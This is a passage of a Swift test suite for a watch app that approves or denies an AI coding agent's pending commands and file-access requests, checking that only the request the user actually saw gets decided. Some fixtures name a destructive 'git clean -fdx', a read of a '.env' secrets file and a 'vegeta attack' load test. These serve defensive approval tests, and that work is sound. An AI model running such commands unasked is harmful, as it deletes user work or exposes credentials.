        XCTAssertNil(decodedLegacy.isWholeCommand)
        XCTAssertNil(decodedLegacy.hostName)
        XCTAssertFalse(decodedLegacy.canAllowOnWatch)

        // 7. Notification userInfo round-trip (whole command, non-command, and legacy missing flag)
        let wholeInfo: [AnyHashable: Any] = [
            "cascadeId": "cas-notif-1",
            "cascadeTitle": "Rate limiter",
            "stepIndex": 5,
            "totalSteps": 7,
            "promptTitle": "Run this command?",
            "commandLine": "vegeta attack -rate=2000/s -duration=30s",
            "isWholeCommand": true,
            "hostName": "MacBook Pro"
        ]
        let parsedWhole = try XCTUnwrap(WatchConnectivityCodec.pendingApproval(fromNotificationUserInfo: wholeInfo))
        XCTAssertEqual(parsedWhole.isWholeCommand, true)
        XCTAssertTrue(parsedWhole.canAllowOnWatch)
        XCTAssertEqual(parsedWhole.hostName, "MacBook Pro")

        let nonCommandInfo: [AnyHashable: Any] = [
            "cascadeId": "cas-notif-2",
            "cascadeTitle": "Rate limiter",
            "stepIndex": 5,
            "totalSteps": 7,
            "promptTitle": "Allow file access?",
            "commandLine": "/Users/dev/svc/.env",
            "isWholeCommand": false,
            "hostName": "MacBook Pro"
        ]
        let parsedNonCmd = try XCTUnwrap(WatchConnectivityCodec.pendingApproval(fromNotificationUserInfo: nonCommandInfo))
        XCTAssertEqual(parsedNonCmd.isWholeCommand, false)
        XCTAssertFalse(parsedNonCmd.canAllowOnWatch)
        XCTAssertEqual(parsedNonCmd.hostName, "MacBook Pro")

        let legacyNotifInfo: [AnyHashable: Any] = [
            "cascadeId": "cas-notif-3",
            "cascadeTitle": "Rate limiter",
            "commandLine": "swift test"
        ]
        let parsedLegacyNotif = try XCTUnwrap(WatchConnectivityCodec.pendingApproval(fromNotificationUserInfo: legacyNotifInfo))
        XCTAssertNil(parsedLegacyNotif.isWholeCommand)
        XCTAssertNil(parsedLegacyNotif.hostName)
        XCTAssertFalse(parsedLegacyNotif.canAllowOnWatch)
    }

    @MainActor
    func testProjectorProjectsMoreThanTwelveSessionsWithLightweightTailAndOnDemandDetail() throws {
        let store = AntigravitySessionStore.makeLiveStore()
        let macHost = RemoteHostInstance(
            instanceId: "mac-1",
            hostname: "MacBook Pro",
            version: "2.42.0",
            channel: .cloudRelay,
            endpointURL: URL(string: "https://antigravity.google.com/r/mac-1")!,
            isOnline: true,
            latencyMs: 18
        )
        store.hosts = [macHost]
        store.activeHost = macHost
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.isDeviceNetworkReachable = true
        store.availableRelayInstances = [
            RelayInstanceInfo(uuid: "mac-1", name: "MacBook Pro", status: .connected)
        ]

        let baseDate = Date(timeIntervalSince1970: 1_760_000_000)
        var summaries: [CascadeSummary] = []
        for idx in 0..<40 {
            let cid = "cas-hist-\(idx)"
            summaries.append(
                CascadeSummary(
                    cascadeId: cid,
                    title: "Session \(idx)",
                    projectSlug: "pocketion",
                    workspaceUri: "file:///Users/dev/pocketion",
                    branchName: "main",
                    status: idx < 2 ? .inProgress : .done,
                    stepCount: 4,
                    currentStepIndex: 4,
                    totalSteps: 4,
                    updatedAt: baseDate.addingTimeInterval(Double(-idx * 60)),
                    isCloud: false,
                    originInstanceUuid: "mac-1",
                    originHostName: "MacBook Pro"
                )
            )
            store.stepsByCascadeId[cid] = [
                CascadeStep(cascadeId: cid, stepIndex: 0, type: .userInput, status: .done, userInput: "User request \(idx)"),
                CascadeStep(
                    cascadeId: cid,
                    stepIndex: 1,
                    type: .plannerResponse,
                    status: .done,
                    plannerResponse: PlannerResponsePayload(response: "Completed response for session \(idx)")
                )
            ]
        }
        store.summaries = summaries

        let projected = WatchCompanionProjector.project(from: store)
        XCTAssertEqual(projected.sessions.count, 40, "Watch projector must not truncate at 12 sessions")

        // First `defaultPreloadedDetailCount` rows carry inline hydrated messages; tail rows stay lightweight.
        XCTAssertTrue(projected.sessions[0].hasHydratedDetails)
        XCTAssertFalse(projected.sessions[0].recentMessages.isEmpty)
        XCTAssertTrue(projected.sessions[5].hasHydratedDetails)
        XCTAssertFalse(projected.sessions[5].recentMessages.isEmpty)

        let tailSession = try XCTUnwrap(projected.sessions.first(where: { $0.cascadeId == "cas-hist-35" }))
        XCTAssertFalse(tailSession.hasHydratedDetails)
        XCTAssertTrue(tailSession.recentMessages.isEmpty)

        // All 40 sessions pack cleanly under the 48 KB WCSession wire cap without dropping any row.
        let packed = try XCTUnwrap(WatchConnectivityCodec.compactSnapshotForWire(projected))
        XCTAssertLessThanOrEqual(packed.data.count, WatchConnectivityCodec.maxWirePayloadBytes)
        XCTAssertEqual(packed.snapshot.sessions.count, 40)

        // On-demand detail projection hydrates full messages and round-trips inside WatchCommandAck.
        let detail = try XCTUnwrap(WatchCompanionProjector.projectSessionDetail(cascadeId: "cas-hist-35", from: store))
        XCTAssertTrue(detail.hasHydratedDetails)
        XCTAssertEqual(detail.recentMessages.count, 2)
        XCTAssertTrue(detail.recentMessages.last?.text.contains("Completed response for session 35") == true)

        let ack = WatchCommandAck(accepted: true, sessionDetail: detail)
        let encodedAck = WatchConnectivityCodec.encodeCommandAckPayload(ack)
        let decodedAck = WatchConnectivityCodec.decodeCommandAckPayload(encodedAck)
        XCTAssertTrue(decodedAck.accepted)
        XCTAssertEqual(decodedAck.sessionDetail?.cascadeId, "cas-hist-35")
        XCTAssertEqual(decodedAck.sessionDetail?.hasHydratedDetails, true)
        XCTAssertEqual(decodedAck.sessionDetail?.recentMessages.count, 2)
    }

    @MainActor
    func testProjectorFiltersSessionsBySelectedHostScopeAndProvidesAllHostsOption() {
        let store = AntigravitySessionStore.makeLiveStore()
        let macBook = RemoteHostInstance(
            instanceId: "mac-1",
            hostname: "MacBook Pro",
            version: "2.42.0",
            channel: .cloudRelay,
            endpointURL: URL(string: "https://antigravity.google.com/r/mac-1")!,
            isOnline: true,
            latencyMs: 20
        )
        let macStudio = RemoteHostInstance(
            instanceId: "studio-2",
            hostname: "Mac Studio",
            version: "2.42.0",
            channel: .cloudRelay,
            endpointURL: URL(string: "https://antigravity.google.com/r/studio-2")!,
            isOnline: true,
            latencyMs: 25
        )
        store.hosts = [macBook, macStudio]
        store.activeHost = macBook
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.isCloudOnline = true
        store.isCloudReauthRequired = false
        store.isDeviceNetworkReachable = true
        store.availableRelayInstances = [
            RelayInstanceInfo(uuid: "mac-1", name: "MacBook Pro", status: .connected),
            RelayInstanceInfo(uuid: "studio-2", name: "Mac Studio", status: .connected)
        ]
        store.summaries = [
            CascadeSummary(
                cascadeId: "cas-mbp",
                title: "MacBook task",
                projectSlug: "svc",
                workspaceUri: "file:///Users/dev/svc",
                branchName: "main",
                status: .inProgress,
                stepCount: 3,
                currentStepIndex: 2,
                totalSteps: 5,
                isCloud: false,
                originInstanceUuid: "mac-1",
                originHostName: "MacBook Pro"
            ),
            CascadeSummary(
                cascadeId: "cas-studio",
                title: "Studio task",
                projectSlug: "ml",
                workspaceUri: "file:///Users/dev/ml",
                branchName: "main",
                status: .done,
                stepCount: 4,
                currentStepIndex: 4,
                totalSteps: 4,
                isCloud: false,
                originInstanceUuid: "studio-2",
                originHostName: "Mac Studio"
            ),
            CascadeSummary(
                cascadeId: "cas-cloud",
                title: "Cloud task",
                projectSlug: "web",
                workspaceUri: "file:///cloud/web",
                branchName: "main",
                status: .inProgress,
                stepCount: 2,
                currentStepIndex: 1,
                totalSteps: 3,
                isCloud: true
            )
        ]

        // 1. All hosts scope -> All hosts row is first & selected, all 3 sessions appear with host prefixes.
        store.selectHostScope(.allHosts)
        let allSnap = WatchCompanionProjector.project(from: store)
        XCTAssertEqual(allSnap.activeDeviceId, "all")
        XCTAssertEqual(allSnap.activeDeviceKind, .allHosts)
        XCTAssertEqual(allSnap.devices.first?.id, "all")
        XCTAssertEqual(allSnap.devices.first?.isSelected, true)
        XCTAssertEqual(allSnap.devices.filter(\.isSelected).count, 1)
        XCTAssertEqual(Set(allSnap.sessions.map(\.cascadeId)), Set(["cas-mbp", "cas-studio", "cas-cloud"]))
        XCTAssertTrue(allSnap.sessions.first(where: { $0.cascadeId == "cas-mbp" })?.statusSubtitle.hasPrefix("MacBook Pro · ") == true)

        // 2. Specific local host scope -> active host filters to its sessions while up to 4 per other host are cached for instant Watch switching.
        store.selectHostScope(.localHost(id: "mac-1", name: "MacBook Pro"))
        let mbpSnap = WatchCompanionProjector.project(from: store)
        XCTAssertEqual(mbpSnap.activeDeviceId, "mac-1")
        XCTAssertEqual(mbpSnap.activeDeviceKind, .laptop)
        XCTAssertEqual(mbpSnap.showsAllHosts, false)
        XCTAssertEqual(mbpSnap.devices.first(where: { $0.id == "all" })?.isSelected, false)
        XCTAssertEqual(mbpSnap.devices.first(where: { $0.id == "mac-1" })?.isSelected, true)
        let mbpDisplayed = mbpSnap.sessions.filter { $0.belongsToActiveHost(in: mbpSnap) }
        XCTAssertEqual(mbpDisplayed.map(\.cascadeId), ["cas-mbp"])
        XCTAssertEqual(mbpDisplayed.first?.statusSubtitle, "2 of 5")
        XCTAssertTrue(mbpSnap.sessions.contains(where: { $0.cascadeId == "cas-studio" && $0.hostId == "studio-2" }))
        XCTAssertTrue(mbpSnap.sessions.contains(where: { $0.cascadeId == "cas-cloud" && $0.hostId == "cloud" }))

        // 3. Cloud scope -> active host filters to Cloud sessions without a redundant "Cloud · " prefix.
        store.selectHostScope(.antigravityCloud)
        let cloudSnap = WatchCompanionProjector.project(from: store)
        XCTAssertEqual(cloudSnap.activeDeviceId, "cloud")
        XCTAssertEqual(cloudSnap.activeDeviceKind, .cloud)
        XCTAssertEqual(cloudSnap.showsAllHosts, false)
        let cloudDisplayed = cloudSnap.sessions.filter { $0.belongsToActiveHost(in: cloudSnap) }
        XCTAssertEqual(cloudDisplayed.map(\.cascadeId), ["cas-cloud"])
        XCTAssertEqual(cloudDisplayed.first?.statusSubtitle, "1 of 3")

        // 4. Single concrete host (no Cloud) -> no redundant All hosts entry.
        store.hosts = [macBook]
        store.isCloudOnline = false
        store.activeHost = RemoteHostInstance(
            instanceId: "mac-1",
            hostname: "MacBook Pro",
            version: "2.42.0",
            channel: .directHost,
            endpointURL: URL(string: "http://127.0.0.1:18443")!,
            isOnline: true,
            latencyMs: 2
        )
        store.summaries = [store.summaries[0]]
        store.selectHostScope(.allHosts)
        let singleHostSnap = WatchCompanionProjector.project(from: store)
        XCTAssertFalse(singleHostSnap.devices.contains(where: { $0.kind == .allHosts }))
        XCTAssertEqual(singleHostSnap.devices.count, 1)
        XCTAssertEqual(singleHostSnap.activeDeviceId, "mac-1")
    }

    func testCompactSnapshotForWireBinarySearchPreservesMaximumLightweightRows() throws {
        var sessions: [WatchSessionSnapshot] = []
        for idx in 0..<260 {
            sessions.append(
                WatchSessionSnapshot(
                    cascadeId: "cas-many-\(idx)",
                    title: "Historical task #\(idx)",
                    status: idx == 0 ? .running : .done,
                    isCloud: false,
                    currentStepIndex: 5,
                    totalSteps: 5,
                    statusSubtitle: idx == 0 ? "5 of 5" : "Done",
                    hostName: "MacBook Pro",
                    hostOnline: true,
                    recentMessages: [],
                    hasHydratedDetails: false
                )
            )
        }
        let giant = WatchCompanionSnapshot(
            activeDeviceId: "mac-1",
            activeDeviceName: "MacBook Pro",
            activeDeviceKind: .laptop,
            activeDeviceOnline: true,
            phoneOnline: true,
            devices: [
                WatchDeviceSnapshot(id: "mac-1", name: "MacBook Pro", kind: .laptop, isOnline: true, runningCount: 1, isSelected: true)
            ],
            sessions: sessions
        )

        let packed = try XCTUnwrap(WatchConnectivityCodec.compactSnapshotForWire(giant))
        XCTAssertLessThanOrEqual(packed.data.count, WatchConnectivityCodec.maxWirePayloadBytes)
        XCTAssertGreaterThan(
            packed.snapshot.sessions.count,
            80,
            "Binary search compaction should preserve maximum lightweight rows instead of dropping to 8"
        )
        XCTAssertEqual(packed.snapshot.sessions.first?.cascadeId, "cas-many-0")
    }

    func testFetchSessionDetailCommandClassification() {
        XCTAssertFalse(WatchRemoteCommandKind.fetchSessionDetail.requiresWristUnlockApproval)
        XCTAssertFalse(WatchRemoteCommandKind.fetchSessionDetail.requiresLivePathOnly)
        XCTAssertFalse(WatchRemoteCommandKind.fetchSessionDetail.allowsOfflineQueueing)
    }

    // MARK: - Watch Sync & Approval Fast-Lane Regression Tests

    @MainActor
    func testProjectorAndValidatorUseSummaryPendingWaitingStepsBeforeStepsLoad() {
        let store = AntigravitySessionStore.makeLiveStore()
        let macHost = RemoteHostInstance(
            instanceId: "mac-1",
            hostname: "MacBook Pro",
            version: "2.42.0",
            channel: .cloudRelay,
            endpointURL: URL(string: "https://antigravity.google.com/r/mac-1")!,
            isOnline: true,
            latencyMs: 22
        )
        store.hosts = [macHost]
        store.activeHost = macHost
        store.hasPairedBackend = true
        store.isDeviceNetworkReachable = true
        store.isLiveBackendConnected = true
        store.availableRelayInstances = [
            RelayInstanceInfo(uuid: "mac-1", name: "MacBook Pro", status: .connected)
        ]

        let waitingStep = CascadeStep(
            cascadeId: "cas-summary-wait",
            stepIndex: 5,
            type: .runCommand,
            status: .waiting,
            runCommand: RunCommandPayload(
                commandId: "cmd-5",
                commandLine: "npm test",
                proposedCommandLine: "npm test",
                cwd: "/workspace/app"
            ),
            requestedInteraction: RequestedInteraction(
                kind: .runCommand,
                runCommand: RunCommandInteractionSpec(
                    proposedCommandLine: "npm test",
                    cwd: "/workspace/app"
                )
            )
        )
        let summary = CascadeSummary(
            cascadeId: "cas-summary-wait",
            title: "Run unit suite",
            workspaceUri: "file:///workspace/app",
            status: .waiting,
            stepCount: 6,
            currentStepIndex: 6,
            totalSteps: 6,
            pendingInteractionTitle: "Fallback title",
            isCloud: false,
            originInstanceUuid: "mac-1",
            originHostName: "MacBook Pro",
            pendingWaitingSteps: [waitingStep]
        )
        store.summaries = [summary]
        store.stepsByCascadeId = [:]

        let snapshot = WatchCompanionProjector.project(from: store)
        let projectedSession = snapshot.sessions.first(where: { $0.cascadeId == "cas-summary-wait" })
        XCTAssertEqual(projectedSession?.pendingApproval?.stepIndex, 5)
        XCTAssertEqual(projectedSession?.pendingApproval?.commandLine, "npm test")
        XCTAssertEqual(snapshot.activeApproval?.stepIndex, 5)

        let exactMatchCmd = WatchRemoteCommand(
            kind: .approveCommand,
            cascadeId: "cas-summary-wait",
            stepIndex: 5,
            wristVerified: true
        )
        XCTAssertTrue(WatchApprovalCommandValidator.validate(exactMatchCmd, in: store).isAllowed)

        let mismatchedCmd = WatchRemoteCommand(
            kind: .approveCommand,
            cascadeId: "cas-summary-wait",
            stepIndex: 4,
            wristVerified: true
        )
        XCTAssertFalse(WatchApprovalCommandValidator.validate(mismatchedCmd, in: store).isAllowed)
    }

    @MainActor
    func testWatchCompanionStateDidChangeFiresWithImmediateOnWaitingTransitions() {
        let store = AntigravitySessionStore.makeLiveStore()
        var recordedImmediates: [Bool] = []
        store.onWatchCompanionStateDidChange = { immediate in
            recordedImmediates.append(immediate)
        }

        let runningSummary = CascadeSummary(
            cascadeId: "cas-hook",
            title: "Hook test",
            workspaceUri: "file:///workspace/app",
            status: .inProgress,
            stepCount: 2,
            currentStepIndex: 2,
            totalSteps: 4
        )
        store.summaries = [runningSummary]
        XCTAssertEqual(recordedImmediates.last, false)

        var waitingSummary = runningSummary
        waitingSummary.status = .waiting
        waitingSummary.pendingInteractionTitle = "git status"
        store.summaries = [waitingSummary]
        XCTAssertEqual(recordedImmediates.last, true)

        let normalStep = CascadeStep(
            cascadeId: "cas-hook",
            stepIndex: 0,
            type: .userInput,
            status: .done,
            userInput: "Check status"
        )
        store.stepsByCascadeId["cas-hook"] = [normalStep]
        XCTAssertEqual(recordedImmediates.last, false)

        let waitingStep = CascadeStep(
            cascadeId: "cas-hook",
            stepIndex: 1,
            type: .runCommand,
            status: .waiting,
            runCommand: RunCommandPayload(
                commandId: "cmd-1",
                commandLine: "git status",
                proposedCommandLine: "git status",
                cwd: "/workspace/app"
            ),
            requestedInteraction: RequestedInteraction(
                kind: .runCommand,
                runCommand: RunCommandInteractionSpec(
                    proposedCommandLine: "git status",
                    cwd: "/workspace/app"
                )
            )
        )
        store.stepsByCascadeId["cas-hook"] = [normalStep, waitingStep]
        XCTAssertEqual(recordedImmediates.last, true)
    }

    @MainActor
    func testSuspendedRefreshForWatchSyncResetsPoolOncePerCycleAndTailSyncsPrioritySessions() async {
        let engine = WatchSyncTestKmpEngineDouble()
        let focusSummary = CascadeSummary(
            cascadeId: "cas-focus",
            title: "Focused session",
            workspaceUri: "file:///workspace/app",
            status: .done,
            stepCount: 3,
            currentStepIndex: 3,
            totalSteps: 3,
            updatedAt: Date().addingTimeInterval(-30)
        )
        let waitingSummary = CascadeSummary(
            cascadeId: "cas-waiting",
            title: "Waiting session",
            workspaceUri: "file:///workspace/app",
            status: .waiting,
            stepCount: 4,
            currentStepIndex: 4,
            totalSteps: 4,
            updatedAt: Date()
        )
        let idleSummary = CascadeSummary(
            cascadeId: "cas-idle",
            title: "Older idle session",
            workspaceUri: "file:///workspace/app",
            status: .done,
            stepCount: 2,
            currentStepIndex: 2,
            totalSteps: 2,
            updatedAt: Date().addingTimeInterval(-120)
        )
        await engine.configure(
            summaries: [focusSummary, waitingSummary, idleSummary],
            stepsByCascadeId: [
                "cas-focus": [
                    CascadeStep(
                        cascadeId: "cas-focus",
                        stepIndex: 2,
                        type: .plannerResponse,
                        status: .done,
                        plannerResponse: PlannerResponsePayload(response: "Latest focus reply")
                    )
                ],
                "cas-waiting": [
                    CascadeStep(
                        cascadeId: "cas-waiting",
                        stepIndex: 3,
                        type: .runCommand,
                        status: .waiting,
                        runCommand: RunCommandPayload(
                            commandId: "cmd-3",
                            commandLine: "swift test",
                            proposedCommandLine: "swift test",
                            cwd: "/workspace/app"
                        ),
                        requestedInteraction: RequestedInteraction(
                            kind: .runCommand,
                            runCommand: RunCommandInteractionSpec(
                                proposedCommandLine: "swift test",
                                cwd: "/workspace/app"
                            )
                        )
                    )
                ]
            ]
        )

        let store = AntigravitySessionStore.makeLiveStore()
        store.kmpEngine = engine
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.isDeviceNetworkReachable = true
        store.activeHost.isOnline = true
        store.activeCascadeId = "cas-focus"
        store.suspendNetworkingForBackground()
        XCTAssertTrue(store.isNetworkingSuspended)

        await store.refreshForWatchSync(focusCascadeId: "cas-focus")
        await store.refreshForWatchSync(focusCascadeId: "cas-focus")

        let poolResets = await engine.resetPoolReasons
        let summaryRefreshes = await engine.refreshSummariesCount
        let tailCalls = await engine.refreshLatestStepsCalls

        XCTAssertEqual(poolResets.count, 1, "Should reset suspended pool once per suspension cycle and reuse warm pool on consecutive polls")
        XCTAssertEqual(summaryRefreshes, 2)
        XCTAssertTrue(tailCalls.contains("cas-focus"))
        XCTAssertTrue(tailCalls.contains("cas-waiting"))
        XCTAssertFalse(tailCalls.contains("cas-idle"))
        XCTAssertEqual(store.stepsByCascadeId["cas-focus"]?.last?.plannerResponse?.response, "Latest focus reply")
        XCTAssertEqual(store.activeSteps.last?.plannerResponse?.response, "Latest focus reply")
        XCTAssertEqual(store.stepsByCascadeId["cas-waiting"]?.last?.stepIndex, 3)
    }

    @MainActor
    func testResolveWaitingApprovalForConversationWithDecisionOverrideAndUnloadedSteps() async {
        let engine = WatchSyncTestKmpEngineDouble()
        let waitingStep = CascadeStep(
            cascadeId: "cas-watch-approve",
            stepIndex: 3,
            type: .runCommand,
            status: .waiting,
            runCommand: RunCommandPayload(
                commandId: "cmd-3",
                commandLine: "npm test",
                proposedCommandLine: "npm test",
                cwd: "/workspace/app"
            ),
            requestedInteraction: RequestedInteraction(
                kind: .runCommand,
                runCommand: RunCommandInteractionSpec(
                    proposedCommandLine: "npm test",
                    cwd: "/workspace/app"
                )
            )
        )
        await engine.configure(
            summaries: [],
            stepsByCascadeId: ["cas-watch-approve": [waitingStep]]
        )

        let store = AntigravitySessionStore.makeLiveStore()
        store.kmpEngine = engine
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.isDeviceNetworkReachable = true
        store.activeHost.isOnline = true
        store.summaries = [
            CascadeSummary(
                cascadeId: "cas-watch-approve",
                title: "Approve from Watch",
                workspaceUri: "file:///workspace/app",
                status: .waiting,
                stepCount: 4,
                currentStepIndex: 4,
                totalSteps: 4,
                pendingInteractionTitle: "npm test"
            )
        ]
        store.stepsByCascadeId = [:]

        var immediateNotified = false
        store.onWatchCompanionStateDidChange = { immediate in
            if immediate { immediateNotified = true }
        }

        let resolved = await store.resolveWaitingApprovalForConversation(
            "cas-watch-approve",
            allow: true,
            preferredStepIndex: 3,
            biometricVerified: true,
            decisionOverride: .allowInConversation
        )

        let checkCount = await engine.checkApprovalStepCount
        let resolvedCalls = await engine.resolvedInteractions

        XCTAssertTrue(resolved)
        XCTAssertEqual(checkCount, 1, "Should use fast-lane checkApprovalStep when steps are unloaded")
        XCTAssertEqual(resolvedCalls.count, 1)
        XCTAssertEqual(resolvedCalls.first?.stepIndex, 3)
        XCTAssertEqual(resolvedCalls.first?.decision, .allowInConversation)
        XCTAssertTrue(immediateNotified)
        XCTAssertEqual(store.summaries.first(where: { $0.cascadeId == "cas-watch-approve" })?.status, .inProgress)
    }

    @MainActor
    func testNotificationApprovalResolvesTheShownRequestWhenStepsAreUnloaded() async {
        let (sent, decidedSteps) = await runUnloadedNotificationApproval(shown: Self.shownStep(index: 3))
        XCTAssertTrue(sent)
        XCTAssertEqual(decidedSteps, [3])
    }

    /// `git status` waits at step 3 now. Deciding anything else the notification showed would act on a
    /// request the user never saw.
    @MainActor
    func testNotificationApprovalIsRefusedWhenAnotherRequestIsWaiting() async {
        let shownRequests: [CascadeStep?] = [
            Self.shownStep(index: 4),
            Self.shownStep(index: 3, command: "git clean -fdx"),
            nil
        ]
        for shown in shownRequests {
            for allow in [true, false] {
                let (sent, decidedSteps) = await runUnloadedNotificationApproval(shown: shown, allow: allow)
                XCTAssertFalse(sent)
                XCTAssertEqual(decidedSteps, [])
            }
        }
    }

    @MainActor
    func testNotificationTellsTheUserWhenTheHostAlreadySettledTheRequest() async {
        let (sent, decidedSteps) = await runUnloadedNotificationApproval(
            shown: Self.shownStep(index: 3),
            hostAnswer: AntigravityRPCError.httpError(statusCode: 500, body: "input not registered for step 3")
        )
        XCTAssertFalse(sent)
        XCTAssertEqual(decidedSteps, [3])
    }

    /// The open chat still holds the request the notification showed, while the newer list names another
    /// one at that step. Only the host knows which copy is old, so its answer decides.
    @MainActor
    func testAStaleCopyOfTheShownRequestIsNotTrustedOverTheHost() async {
        let shown = Self.shownStep(index: 3)
        let other = Self.shownStep(index: 3, command: "git clean -fdx")
        for (live, decided) in [(other, []), (shown, [3])] {
            for allow in [true, false] {
                let engine = WatchSyncTestKmpEngineDouble()
                await engine.configure(summaries: [], stepsByCascadeId: [Self.notificationCascadeId: [live]])
                let store = AntigravitySessionStore.makeLiveStore()
                store.kmpEngine = engine
                store.hasPairedBackend = true
                store.isLiveBackendConnected = true
                store.stepsByCascadeId = [Self.notificationCascadeId: [shown]]
                store.summaries = [
                    CascadeSummary(
                        cascadeId: Self.notificationCascadeId,
                        title: "Rewound conversation",
                        workspaceUri: "file:///workspace/app",
                        status: .waiting,
                        stepCount: 4,
                        currentStepIndex: 4,
                        totalSteps: 4,
                        pendingWaitingSteps: [other]
                    )
                ]

                let sent = await store.resolveShownApproval(
                    Self.notificationCascadeId,
                    requestId: ApprovalRequestReference(step: shown).encoded,
                    allow: allow
                )

                XCTAssertEqual(sent, !decided.isEmpty)
                let steps = await engine.resolvedInteractions.map(\.stepIndex)
                XCTAssertEqual(steps, decided)
            }
        }
    }

    /// Nothing on the phone knows about the rewind yet, so only the host can tell the two requests apart.
    @MainActor
    func testAllowForAFileNeverReachesWhateverWaitsAtItsStepNow() async {
        let shown = Self.requestStep(Self.fileRequest("file:///workspace/app/a.txt"))
        let cases: [(waitingNow: CascadeStep, decided: [Int])] = [
            (Self.requestStep(Self.fileRequest("file:///workspace/app/b.txt")), []),
            (Self.shownStep(index: 3, command: "git clean -fdx"), []),
            (shown, [3])
        ]
        for (waitingNow, decided) in cases {
            let engine = WatchSyncTestKmpEngineDouble()
            await engine.configure(summaries: [], stepsByCascadeId: [Self.notificationCascadeId: [waitingNow]])
            let store = AntigravitySessionStore.makeLiveStore()
            store.kmpEngine = engine
            store.hasPairedBackend = true
            store.isLiveBackendConnected = true
            store.stepsByCascadeId = [Self.notificationCascadeId: [shown]]

            let sent = await store.resolveShownApproval(
                Self.notificationCascadeId,
                requestId: ApprovalRequestReference(step: shown).encoded,
                allow: true
            )

            XCTAssertEqual(sent, !decided.isEmpty)
            let steps = await engine.resolvedInteractions.map(\.stepIndex)
            XCTAssertEqual(steps, decided)
            // Being told to look again only helps when the screen then shows what the host waits for.
            if !sent {
                let current = store.waitingStep(forCascadeId: Self.notificationCascadeId)
                XCTAssertEqual(current?.effectiveRequestedInteraction, waitingNow.effectiveRequestedInteraction)
            }
        }
    }

    @MainActor
    func testARefusalInTheChatShowsTheRequestThatWaitsNow() async {
        for asker in [nil, "subagent-1"] {
            let shown = Self.requestStep(Self.fileRequest("file:///workspace/app/a.txt"), askedBy: asker)
            let waitingNow = Self.requestStep(Self.fileRequest("file:///workspace/app/b.txt"))
            let engine = WatchSyncTestKmpEngineDouble()
            await engine.configure(summaries: [], stepsByCascadeId: [Self.notificationCascadeId: [waitingNow]])
            await engine.setInteractionError(AntigravityRPCError.httpError(statusCode: 409, body: "The approval changed."))
            let store = AntigravitySessionStore.makeLiveStore()
            store.kmpEngine = engine
            store.hasPairedBackend = true
            store.isLiveBackendConnected = true
            store.activeCascadeId = Self.notificationCascadeId
            if asker == nil {
                store.stepsByCascadeId = [Self.notificationCascadeId: [shown]]
            } else {
                store.pendingSubagentWaitingStepsByCascadeId = [Self.notificationCascadeId: [shown]]
            }

            store.resolveWaitingStep(stepIndex: 3, decision: .allowOnce, stepOverride: shown)

            var current: CascadeStep?
            for _ in 0..<200 {
                current = store.waitingStep(forCascadeId: Self.notificationCascadeId)
                if current?.effectiveRequestedInteraction == waitingNow.effectiveRequestedInteraction { break }
                try? await Task.sleep(for: .milliseconds(10))
            }
            XCTAssertEqual(current?.effectiveRequestedInteraction, waitingNow.effectiveRequestedInteraction)
            XCTAssertEqual(current?.waitingInteractionKey, shown.waitingInteractionKey)

            // The second half of a double tap lands on a request that nobody has read yet.
            guard let current else { return XCTFail("The current request is missing") }
            await engine.setInteractionError(nil)
            store.resolveWaitingStep(stepIndex: 3, decision: .allowOnce, stepOverride: current)
            let sentAgain = await store.resolveShownApproval(
                Self.notificationCascadeId,
                requestId: ApprovalRequestReference(step: current).encoded,
                allow: true
            )
            XCTAssertFalse(sentAgain)
            let early = await engine.resolvedInteractions.count
            XCTAssertEqual(early, 1)

            try? await Task.sleep(for: .seconds(AntigravitySessionStore.unreadRequestHold))
            let sentLater = await store.resolveShownApproval(
                Self.notificationCascadeId,
                requestId: ApprovalRequestReference(step: current).encoded,
                allow: true
            )
            XCTAssertTrue(sentLater)
            let decided = await engine.resolvedInteractions.count
            XCTAssertEqual(decided, 2)
        }
    }

    @MainActor
    func testARequestThatJustReplacedAnotherCanBeDeniedAtOnce() async {
        let waitingNow = Self.requestStep(Self.fileRequest("file:///workspace/app/b.txt"))
        let engine = WatchSyncTestKmpEngineDouble()
        await engine.configure(summaries: [], stepsByCascadeId: [Self.notificationCascadeId: [waitingNow]])
        let store = AntigravitySessionStore.makeLiveStore()
        store.kmpEngine = engine
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.stepsByCascadeId = [
            Self.notificationCascadeId: [Self.requestStep(Self.fileRequest("file:///workspace/app/a.txt"))]
        ]
        store.showCurrentRequest(waitingNow, cascadeId: Self.notificationCascadeId)

        let denied = await store.resolveShownApproval(
            Self.notificationCascadeId,
            requestId: ApprovalRequestReference(step: waitingNow).encoded,
            allow: false
        )

        XCTAssertTrue(denied)
    }

    /// The card puts the ring on the button that was tapped, so a Deny must not look like an Allow.
    @MainActor
    func testTheAnswerThatIsOnItsWayIsKnown() async {
        let step = Self.requestStep(Self.fileRequest("file:///workspace/app/a.txt"))
        for decision in [InteractionDecision.reject, .allowOnce, .allowInConversation, .alwaysAllow] {
            let engine = WatchSyncTestKmpEngineDouble()
            await engine.configure(summaries: [], stepsByCascadeId: [:])
            let store = AntigravitySessionStore.makeLiveStore()
            store.kmpEngine = engine
            store.hasPairedBackend = true
            store.isLiveBackendConnected = true
            store.activeCascadeId = Self.notificationCascadeId
            store.stepsByCascadeId = [Self.notificationCascadeId: [step]]
            XCTAssertNil(store.submittingApproval(for: step))

            store.resolveWaitingStep(stepIndex: 3, decision: decision, stepOverride: step)
            XCTAssertEqual(store.submittingApproval(for: step), decision)

            for _ in 0..<200 where store.isSubmittingApproval(for: step) {
                try? await Task.sleep(for: .milliseconds(10))
            }
            XCTAssertNil(store.submittingApproval(for: step), "It has arrived")
        }
    }

    /// The finger was already on its way when the sync put another request under it.
    @MainActor
    func testARequestThatTheSyncReplacedIsNotAllowedAtOnce() async {
        for asker in [nil, "subagent-1"] as [String?] {
            func step(_ file: String) -> CascadeStep {
                Self.requestStep(Self.fileRequest("file:///workspace/app/\(file)"), askedBy: asker)
            }
            let engine = WatchSyncTestKmpEngineDouble()
            await engine.configure(summaries: [], stepsByCascadeId: [:])
            let store = AntigravitySessionStore.makeLiveStore()
            store.kmpEngine = engine
            store.hasPairedBackend = true
            store.isLiveBackendConnected = true
            store.activeCascadeId = Self.notificationCascadeId
            func sync(_ step: CascadeStep) {
                if asker == nil {
                    store.stepsByCascadeId = [Self.notificationCascadeId: [step]]
                } else {
                    store.pendingSubagentWaitingStepsByCascadeId = [Self.notificationCascadeId: [step]]
                }
            }
            sync(step("a.txt"))
